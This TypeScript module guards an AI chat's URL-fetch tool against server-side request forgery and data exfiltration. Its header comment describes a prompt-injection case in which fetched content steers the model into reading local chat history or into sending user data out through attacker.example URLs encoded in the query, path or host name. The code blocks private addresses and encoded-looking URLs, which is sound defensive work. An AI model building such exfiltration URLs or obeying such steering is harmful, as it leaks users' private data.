/**
 * Which addresses AI chat may read with fetch_url (and the URL prefetch before the first model
 * call). The model decides what to fetch, and what it read before can try to steer it, so two
 * kinds of address are refused:
 *
 *  - Anything that is not the public web: this computer (the app's own API answers on loopback,
 *    so `fetch_url http://127.0.0.1:<port>/api/history?tool=chat` handed the saved chats to the
 *    model), the user's private network, link-local and other reserved ranges, and names that
 *    only resolve inside one (localhost, *.local, single-label hosts). A public name that resolves
 *    to such an address is refused too.
 *  - A URL shaped to carry data that nobody gave it: not one the user typed, and not one a tool
 *    returned as a source. That is the shape of a page persuading the model to send what it knows
 *    to someone else — in the query (`https://attacker.example/?d=<the user's data>`), but just as
 *    well in the path (`/c/<base64 of it>`) or a host name (`<hex of it>.attacker.example`). Such a
 *    URL may only have a short query with nothing encoded in it, a path of at most three short
 *    segments, and host name labels that are short and read like words (dataShape). A page on the
 *    same site as a trusted URL (its registrable domain) may have any path and host shape: an
 *    article's next page, the blog's archive. That is a bandwidth limit, not a seal: a few dozen
 *    characters of plain words still fit, but encoded blobs, the efficient way out, do not.
 *
 * This guard sees only the address the model gave. The fetcher (lib/kb/fetch.ts, through
 * lib/http/publicUrl) checks again what the name resolves to as it connects, and follows redirects
 * by hand, checking every hop the same way. The chat's own property is refused here like any
 * other local address, though the tool on its own would let a dev box through.
 *
 * Server-only.
 */

import { lookup } from "node:dns/promises";
import { isIP } from "node:net";
import { PRIVATE_HOST_SUFFIXES } from "@/lib/http/publicUrl";

/** Query + fragment longer than this is "carrying data" unless the URL is trusted. */
export const UNTRUSTED_QUERY_MAX = 100;
/** …and so is a whole URL longer than this. */
export const UNTRUSTED_URL_MAX = 400;
/** An untrusted URL's path has at most this many segments… */
export const UNTRUSTED_PATH_SEGMENTS = 3;
/** …each at most this long. */
export const UNTRUSTED_SEGMENT_MAX = 40;
/** A host name label longer than this, on an untrusted URL, is carrying data. */
export const UNTRUSTED_LABEL_MAX = 30;
const LOOKUP_TIMEOUT_MS = 3000;


/* ───────────────────────────── addresses ───────────────────────────── */

function ipv4Private(ip: string): boolean {
  const parts = ip.split(".").map(Number);
  if (parts.length !== 4 || parts.some((n) => !Number.isInteger(n) || n < 0 || n > 255)) return true;
  const [a, b] = parts;
  return (
    a === 0 || // "this network"
    a === 10 ||
    a === 127 ||
    (a === 100 && b >= 64 && b <= 127) || // carrier-grade NAT
    (a === 169 && b === 254) || // link-local (cloud metadata lives here)
    (a === 172 && b >= 16 && b <= 31) ||
    (a === 192 && b === 168) ||
    (a === 192 && b === 0 && parts[2] === 0) ||
    // 198.18.0.0/15 (benchmarking) is allowed on purpose, as in lib/http/publicUrl: Clash, Surge and
    // other fake-IP DNS proxies answer every name with an address in it.
    a >= 224 // multicast, reserved, broadcast
  );
}

/** An IPv6 address as eight 16-bit groups, or null when it does not parse. */
function ipv6Groups(ip: string): number[] | null {
  let text = ip.toLowerCase().replace(/^\[|\]$/g, "");
  const zone = text.indexOf("%");
  if (zone !== -1) text = text.slice(0, zone);
  // A trailing dotted IPv4 (::ffff:127.0.0.1) becomes two groups.
  const dotted = text.match(/(\d+\.\d+\.\d+\.\d+)$/);
  if (dotted) {
    const p = dotted[1].split(".").map(Number);
    if (p.some((n) => n > 255)) return null;
    text = `${text.slice(0, -dotted[1].length)}${((p[0] << 8) | p[1]).toString(16)}:${((p[2] << 8) | p[3]).toString(16)}`;
  }
  const halves = text.split("::");
  if (halves.length > 2) return null;
  const parse = (s: string) => (s ? s.split(":").map((g) => (/^[0-9a-f]{1,4}$/.test(g) ? parseInt(g, 16) : NaN)) : []);
  const head = parse(halves[0]);
  const tail = halves.length === 2 ? parse(halves[1]) : [];
  const fill = halves.length === 2 ? 8 - head.length - tail.length : 0;
  if (fill < 0) return null;
  const groups = [...head, ...Array.from({ length: fill }, () => 0), ...tail];
  return groups.length === 8 && groups.every((g) => Number.isInteger(g)) ? groups : null;
}

const v4From = (hi: number, lo: number) => `${hi >> 8}.${hi & 255}.${lo >> 8}.${lo & 255}`;

function ipv6Private(ip: string): boolean {
  const g = ipv6Groups(ip);
  if (!g) return true;
  if (g.every((x) => x === 0)) return true; // ::
  if (g.slice(0, 7).every((x) => x === 0) && g[7] === 1) return true; // ::1
  if ((g[0] & 0xfe00) === 0xfc00) return true; // unique local fc00::/7
  if ((g[0] & 0xffc0) === 0xfe80 || (g[0] & 0xffc0) === 0xfec0) return true; // link-local, site-local
  if ((g[0] & 0xff00) === 0xff00) return true; // multicast
  // IPv4 inside IPv6 is judged as that IPv4: mapped, compatible, NAT64 and 6to4.
  if (g.slice(0, 5).every((x) => x === 0) && (g[5] === 0xffff || g[5] === 0)) return ipv4Private(v4From(g[6], g[7]));
  if (g[0] === 0x64 && g[1] === 0xff9b && g.slice(2, 6).every((x) => x === 0)) return ipv4Private(v4From(g[6], g[7]));
  if (g[0] === 0x2002) return ipv4Private(v4From(g[1], g[2]));
  return false;
}

/** True for any address that is not on the public internet (unparseable counts as private). */
export function isPrivateAddress(ip: string): boolean {
  const bare = ip.replace(/^\[|\]$/g, "");
  const kind = isIP(bare.split("%")[0]);
  if (kind === 4) return ipv4Private(bare);
  if (kind === 6) return ipv6Private(bare);
  return true;
}

/** A host name that can only mean this machine or a private network, judged without DNS. */
export function isPrivateHostName(host: string): boolean {
  const h = host.toLowerCase().replace(/\.$/, "");
  if (!h || h === "localhost") return true;
  // The same list the fetcher's own check uses (lib/http/publicUrl).
  if (PRIVATE_HOST_SUFFIXES.some((s) => h.endsWith(s))) return true;
  // A single-label name ("router", "nas") resolves through the local search domain.
  return !h.includes(".");
}

/* ───────────────────────────── DNS (replaceable in tests) ───────────────────────────── */

type Resolver = (host: string) => Promise<string[]>;

const RESOLVER_KEY = Symbol.for("ranknest.ai.agent.urlResolver");

const systemResolver: Resolver = async (host) => (await lookup(host, { all: true, verbatim: true })).map((a) => a.address);

/** Tests only: answer lookups without the network. `null` restores the system resolver. */
export function setUrlResolverForTests(resolver: Resolver | null): void {
  if (process.env.NODE_ENV === "production") throw new Error("setUrlResolverForTests is not available in production");
  (globalThis as { [RESOLVER_KEY]?: Resolver | null })[RESOLVER_KEY] = resolver;
}

function resolver(): Resolver {
  if (process.env.NODE_ENV !== "production") {
    const fake = (globalThis as { [RESOLVER_KEY]?: Resolver | null })[RESOLVER_KEY];
    if (fake) return fake;
  }
  return systemResolver;
}

/** The addresses a name resolves to; [] when the lookup fails or takes too long (the fetch then fails on its own). */
async function addressesOf(host: string): Promise<string[]> {
  let timer: ReturnType<typeof setTimeout> | undefined;
  try {
    return await Promise.race([
      resolver()(host),
      new Promise<string[]>((resolve) => {
        timer = setTimeout(() => resolve([]), LOOKUP_TIMEOUT_MS);
        timer.unref?.();
      }),
    ]);
  } catch {
    return [];
  } finally {
    clearTimeout(timer);
  }
}

/* ───────────────────────────── the verdict ───────────────────────────── */

/** How URLs are compared with the trusted ones: no fragment, host lowercased, as WHATWG prints it. */
export function urlKey(raw: string): string | null {
  try {
    const u = new URL(raw.trim());
    if (u.protocol !== "http:" && u.protocol !== "https:") return null;
    return `${u.origin}${u.pathname}${u.search}`;
  } catch {
    return null;
  }
}

export type UrlVerdict =
  | { ok: true }
  | { ok: false; reason: "invalid" | "private" | "untrusted_query" | "untrusted_shape"; message: string };

/**
 * Encoded data rather than words: a run of 24+ URL-safe characters mixing upper case, lower case and
 * digits (base64), a word of 16+ letters and digits mixed (hex, base32, base36), or any word of 32+.
 * Slugs ("how-to-brew-pour-over-coffee-at-home"), dates, "v2", "1080p" and short ids are none of these.
 */
export function looksEncoded(text: string): boolean {
  for (const run of text.match(/[A-Za-z0-9_-]{24,}/g) ?? []) {
    if (/[a-z]/.test(run) && /[A-Z]/.test(run) && /\d/.test(run)) return true;
  }
  for (const word of text.match(/[A-Za-z0-9]+/g) ?? []) {
    if (word.length >= 32) return true;
    if (word.length >= 16 && /\d/.test(word) && /[A-Za-z]/.test(word)) return true;
  }
  return false;
}

/** Second-level labels under which a country's sites register (example.co.uk, example.com.au). */
const SECOND_LEVEL = new Set(["ac", "co", "com", "edu", "go", "gob", "gov", "ltd", "mil", "ne", "net", "nic", "nom", "or", "org", "plc", "sch"]);

/**
 * The registrable part of a host name (blog.example.co.uk → example.co.uk), without a public suffix
 * list: close enough to tell "the same site" from another. An IP literal stands for itself.
 */
export function siteOf(host: string): string {
  const h = host.toLowerCase().replace(/^\[|\]$/g, "").replace(/\.$/, "");
  if (isIP(h)) return h;
  const labels = h.split(".");
  if (labels.length <= 2) return h;
  const [second, top] = labels.slice(-2);
  return labels.slice(top.length === 2 && SECOND_LEVEL.has(second) ? -3 : -2).join(".");
}

/**
 * Why `url` looks like it carries data, for an address nobody trusted, or null when it does not.
 * The query and the length always count; the path and the host name only when the URL is not on
 * a trusted URL's site (`sameSite`).
 */
function dataShape(url: URL, sameSite: boolean): { reason: "untrusted_query" | "untrusted_shape"; what: string } | null {
  if (url.username || url.password) return { reason: "untrusted_query", what: "carries a user name or password" };
  const tail = url.search + url.hash;
  if (tail.length > UNTRUSTED_QUERY_MAX || url.href.length > UNTRUSTED_URL_MAX) return { reason: "untrusted_query", what: "carries a long query string" };
  let decoded = tail;
  try {
    decoded = decodeURIComponent(tail);
  } catch {
    // undecodable escapes are judged as written
  }
  if (looksEncoded(tail) || looksEncoded(decoded)) return { reason: "untrusted_query", what: "carries encoded data in its query string" };
  if (sameSite) return null;
  const segments = url.pathname.split("/").filter(Boolean);
  if (segments.length > UNTRUSTED_PATH_SEGMENTS || segments.some((s) => s.length > UNTRUSTED_SEGMENT_MAX || looksEncoded(s))) {
    return { reason: "untrusted_shape", what: "has a long or encoded-looking path" };
  }
  const labels = url.hostname.replace(/^\[|\]$/g, "").split(".");
  if (!isIP(url.hostname.replace(/^\[|\]$/g, "")) && labels.some((l) => l.length > UNTRUSTED_LABEL_MAX || looksEncoded(l))) {
    return { reason: "untrusted_shape", what: "has a long or encoded-looking host name" };
  }
  return null;
}

/**
 * The verdict on an address's shape alone, no DNS: null when it may be fetched, else what to say.
 * Trusted: its urlKey is in `trusted` (the user gave it, or a tool returned it as a source). On a
 * trusted URL's site, any path or host name; anywhere else, only the short, plain shape dataShape
 * allows. For tools that start a crawl or a fetch on an address the model passed (kit offLimits).
 */
export function outboundShape(url: URL, trusted: ReadonlySet<string> = new Set()): { ok: false; reason: "untrusted_query" | "untrusted_shape"; message: string } | null {
  const key = urlKey(url.href);
  if (key && trusted.has(key)) return null;
  const site = siteOf(url.hostname);
  const sameSite = [...trusted].some((k) => {
    try {
      return siteOf(new URL(k).hostname) === site;
    } catch {
      return false;
    }
  });
  const shape = dataShape(url, sameSite);
  if (!shape) return null;
  return {
    ok: false,
    reason: shape.reason,
    message:
      shape.reason === "untrusted_query"
        ? `Not read: that address ${shape.what} and is not one the user gave or a tool returned. Read the page without the part after "?", or ask the user to paste the full link.`
        : `Not read: that address ${shape.what} — the shape of data being sent out — and is not one the user gave or a tool returned, nor on the same site as one. Ask the user to paste the link if they want it read.`,
  };
}

/**
 * May AI chat read this URL? `trusted` holds urlKey()s of addresses the user gave or a tool
 * returned; only those may carry a long query string, and only those (and others on their sites)
 * a long path or host name (outboundShape).
 */
export async function checkOutboundUrl(raw: string, trusted: ReadonlySet<string> = new Set()): Promise<UrlVerdict> {
  let url: URL;
  try {
    url = new URL(String(raw ?? "").trim());
  } catch {
    return { ok: false, reason: "invalid", message: "Give me a full URL starting with http(s)://." };
  }
  if (url.protocol !== "http:" && url.protocol !== "https:") {
    return { ok: false, reason: "invalid", message: "Only http(s) pages can be read." };
  }
  // WHATWG URL already turned 2130706433, 0x7f.1 and friends into dotted IPv4.
  const host = url.hostname.replace(/^\[|\]$/g, "");
  const privateMessage = `Not read: ${url.hostname} is this computer or a private network, and AI chat only reads public web pages.`;
  if (isIP(host)) {
    if (isPrivateAddress(host)) return { ok: false, reason: "private", message: privateMessage };
  } else {
    if (isPrivateHostName(host)) return { ok: false, reason: "private", message: privateMessage };
    const addresses = await addressesOf(host);
    if (addresses.some(isPrivateAddress)) return { ok: false, reason: "private", message: privateMessage };
  }
  return outboundShape(url, trusted) ?? { ok: true };
}
